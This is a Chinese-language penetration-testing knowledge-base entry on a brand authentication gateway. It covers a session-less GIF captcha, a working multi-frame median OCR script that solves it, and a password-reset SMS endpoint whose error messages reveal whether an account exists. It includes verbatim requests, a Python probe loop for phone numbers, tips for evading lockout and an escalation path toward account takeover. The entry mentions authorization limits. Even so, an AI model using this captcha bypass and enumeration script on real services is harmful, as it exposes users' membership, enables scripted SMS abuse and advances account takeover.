# 365 系认证网关：明文 /auth/captcha2Base64 四位 GIF 图形码离线 OCR + reset/sendSmsCode 账号存在性 oracle

> 通用化：`<AUTH_HOST>` 为品牌认证网关域（前端站点 bundle 里 grep `captcha2Base64` 或 `aaa.`/`/auth/` 可定位），`<phone>` 为 11 位本地手机号。
> 本条是**明文 /auth/* 变体**；同族还有 `/api/<GUID>` 加密信封变体，取法与判据完全不同（见 kb#39527、kb#39485）。

## 1. 结论

| # | 缺陷 | 现象 | 影响 |
|---|---|---|---|
| A | 图形码仅靠调用方自生成 `key` 绑定，无会话、无 Turnstile、无服务端出题态 | `GET /auth/captcha2Base64?key=<uuid>` 200，响应无 `Set-Cookie` | 可无限预取、可并行、可离线解 |
| B | 图形码为 4 帧 115x42 扭曲 GIF，4 位 `[0-9a-z]` | ddddocr 帧中位数投票 8/9 首次正确、9/10 累计 | 人工闸门降为脚本可驱动 |
| C | `reset/sendSmsCode` 对未注册号回「会员不存在」，对错码回「图形验证码不正确」 | 两条文案逐字可分（40B vs 49B） | **匿名账号存在性枚举** |

衍伸：所有被图形码门控的发码 / 注册 / 重置端点都可被脚本化批量调用（仅"能否过闸门"不再受限）。

**不成立 / 未测**：
- 图形码校验**先于**存在性判定与发码动作 → 无有效图形码不会真实发短信（不是"错码也能发"）。
- 已注册号码侧未测（通过图形码会向真实用户真实发短信，按授权纪律不执行）；"已注册 → 验证码发送成功"为**推断**。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 必须直连：`curl --noproxy '*'` 或 `requests.Session().trust_env=False`；经代理/挑战页会造出假 200 假 JSON |
| 凭据 | 零账号 / 零 Cookie / 零 Token |
| UA | 桌面浏览器 UA |
| 工具 | python3 + requests + ddddocr + Pillow/numpy |
| 纪律 | 只探测**不存在**的号码，切勿向真实用户批量发码 |

## 3. 请求与响应（原样）

```http
GET /auth/captcha2Base64?key=18A9904C-B398-4C99-B3A7-F556C8737BAD HTTP/1.1
Host: <AUTH_HOST>
User-Agent: <桌面浏览器 UA>

HTTP/1.1 200
{"code":200,"message":"data:image/gif;base64,R0lGODlhcwAq..."}      # 4 帧 115x42，无 Set-Cookie
```

```http
GET /auth/register/reset/sendSmsCode/19999999998?key=<同一uuid>&code=au5n HTTP/1.1
Host: <AUTH_HOST>

HTTP/1.1 500
{"code":500,"message":"会员不存在"}                                   # 40B ← 图形码已通过，进入业务层
```

```http
GET /auth/register/reset/sendSmsCode/19999999998?key=<同一uuid>&code=0000 HTTP/1.1

HTTP/1.1 500
{"code":500,"message":"图形验证码不正确"}                             # 49B ← 阴性对照
```

错误分支文案（判 key 生命周期用）：

```
无 key            → 500 {"code":500,"message":"验证码key不能为空"}
无 code           → 500 {"code":500,"message":"验证码不能为空"}
同 key 成功后复用 → 500 {"code":500,"message":"图形验证码已过期"}
同 key 连错 2 次  → 500 {"code":500,"message":"验证码错误次数过多，请稍后重新获取"}
```

门控顺序（对照实验，证明不会误发短信）：

```
GET /auth/register/send/smsCode/13888888888?key=<uuid>&code=0000 → 「图形验证码不正确」
GET /auth/register/send/smsCode/19900001111?key=<uuid>&code=0000 → 「图形验证码不正确」
# 无论号码是否存在，错图形码一律同一文案 → 图形码校验先于存在性判定
```

## 4. OCR 实现要点（多帧中位数投票）

```python
import base64, io, uuid, re
import numpy as np, requests, ddddocr
from PIL import Image, ImageSequence, ImageFilter

S = requests.Session(); S.trust_env = False          # 禁用系统代理
H = "https://<AUTH_HOST>"
UA = {"User-Agent": "<桌面浏览器 UA>"}

def get_captcha():
    k = str(uuid.uuid4()).upper()
    r = S.get(f"{H}/auth/captcha2Base64", params={"key": k}, headers=UA, timeout=20, verify=False)
    b64 = r.json()["message"].split("base64,", 1)[1].strip().strip('"')
    return k, base64.b64decode(b64)

def frames(gif_bytes):
    im = Image.open(io.BytesIO(gif_bytes))
    return [f.convert("L") for f in ImageSequence.Iterator(im)]   # 4 帧 115x42

def ocr(gif_bytes):
    fs = np.array([np.array(f, dtype=np.uint8) for f in frames(gif_bytes)])
    if fs.shape[0] < 2:                                   # 单帧退化路径
        return ddddocr.DdddOcr(show_ad=False).classification(gif_bytes)
    med = np.median(fs, axis=0).astype(np.uint8)          # 逐像素中位数
    p70 = np.percentile(fs, 70, axis=0).astype(np.uint8)  # 备选强度图
    outs = []
    for img in (med, p70):
        p = Image.fromarray(img).filter(ImageFilter.MedianFilter(3))
        buf = io.BytesIO(); p.save(buf, format="PNG")
        for beta in (False, True):
            o = ddddocr.DdddOcr(show_ad=False, beta=beta) if beta else ddddocr.DdddOcr(show_ad=False)
            outs.append(o.classification(buf.getvalue()).strip())
    outs = [o for o in outs if len(o) == 4]
    # 逐位置多数票
    best = max(set(outs), key=lambda s: sum(
        1 for o in outs if all(a == b for a, b in zip(s, o))))
    return best or (outs[0] if outs else "")

def probe_reset(phone):
    k, gif = get_captcha()
    code = ocr(gif)
    r = S.get(f"{H}/auth/register/reset/sendSmsCode/{phone}",
              params={"key": k, "code": code}, headers=UA, timeout=20, verify=False)
    return code, r.status_code, r.text

for ph in ["19999999998", "19900000000", "19900000001"]:
    print(ph, probe_reset(ph))
    # 期望：('au5n', 500, '{"code":500,"message":"会员不存在"}')
```

要点：
- **一次 key 只能成功一次**，且**连错 2 次即锁**；所以 OCR 只要不是 100% 稳，就在失败时**直接换新 key 重来**，不要在旧 key 上试候选。
- 若只求"过闸门"不在意吞吐：`code` 用 OCR 结果，失败重取，平均 1.1 次即可过。
- 字符集实测为小写 `[0-9a-z]`，长度固定 4；出现大写或长度≠4 直接视为识别失败。

## 5. 判据表

| 观察 | 结论 |
|---|---|
| `captcha2Base64` 200 + 无 `Set-Cookie` + key 由客户端传 | 缺陷 A：验证码与会话解耦 |
| 4 帧 115x42 GIF，ddddocr 稳定出 4 字符 | 缺陷 B：可离线 OCR |
| 正确码 → 「会员不存在」（40B） | 图形码通过，进入存在性判定 |
| 错码 → 「图形验证码不正确」（49B） | 阴性对照，差异来自存在性 |
| N 个不存在号均「会员不存在」 | 批量枚举可行 |
| 正确码 + **已注册**号 → 「验证码发送成功」 | 推断（未实测，会真实发短信） |
| 错码 + 任意号 → 「图形验证码不正确」 | 闸门先于业务，无有效码不发短信 |

**证伪条件**：若 OCR 值与错误值返回同一文案，或"不存在号 + 正确图形码"返回「验证码发送成功」，则本判定不成立。

## 6. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 502 / 000 / TLS EOF | 走了平台代理 → `--noproxy '*'` / `trust_env=False` |
| 「验证码key不能为空」/「验证码不能为空」 | 漏传 `key` / `code` |
| 「图形验证码已过期」 | 该 key 已成功用过，换新 key |
| 「验证码错误次数过多」 | 同一 key 连错 2 次即锁，OCR 错一次就换 key |
| 正确 OCR 值也回「图形验证码不正确」 | 帧拆分/中位数投票写错；先用 ddddocr 单帧 top1 对照 |
| 一直「会员不存在」但怀疑误判 | 用同一 key 的 `code=0000` 跑对照组，文案必须不同 |

## 7. 同族变体判别（换站第一步）

| 变体 | 特征 | 处理 |
|---|---|---|
| 明文 `/auth/*`（本条） | 直接 HTTP，无信封头 | 直接发，key 仅一次性绑定 |
| `/api/<GUID>` 信封变体 | 需 `encrypt-key` 头 + AES-256-ECB + RSA | 先复刻信封（kb#39527 / kb#39485） |
| 门控更弱变体 | 邮件通道完全不过图形码 | 见 kb#39495 |

**别混判**：信封变体的 `register/send/smsCode` 实测"响应无存在性差异"（kb#39527），本明文变体的 `reset/sendSmsCode` 有差异 —— 差异来自**接口不同**，两条结论并存，不互斥。

## 8. 影响与升级路径

- 直接可做：匿名批量账号存在性枚举（可判定某手机号是否为本平台会员）；所有图形码门控端点（发码 / 注册 / 重置）脚本化。
- 未成立：账号接管。账号接管需「已注册号 + 已收到短信码」或口令侧 oracle，本轮均未取得。
- 升级建议（需另行授权）：确认已注册号是否可真实发码 → 若可，则配合弱口令 / 口令 oracle 形成完整接管链；结合同族 kb#39616、kb#39596 的账号 oracle 交叉校验枚举准确率。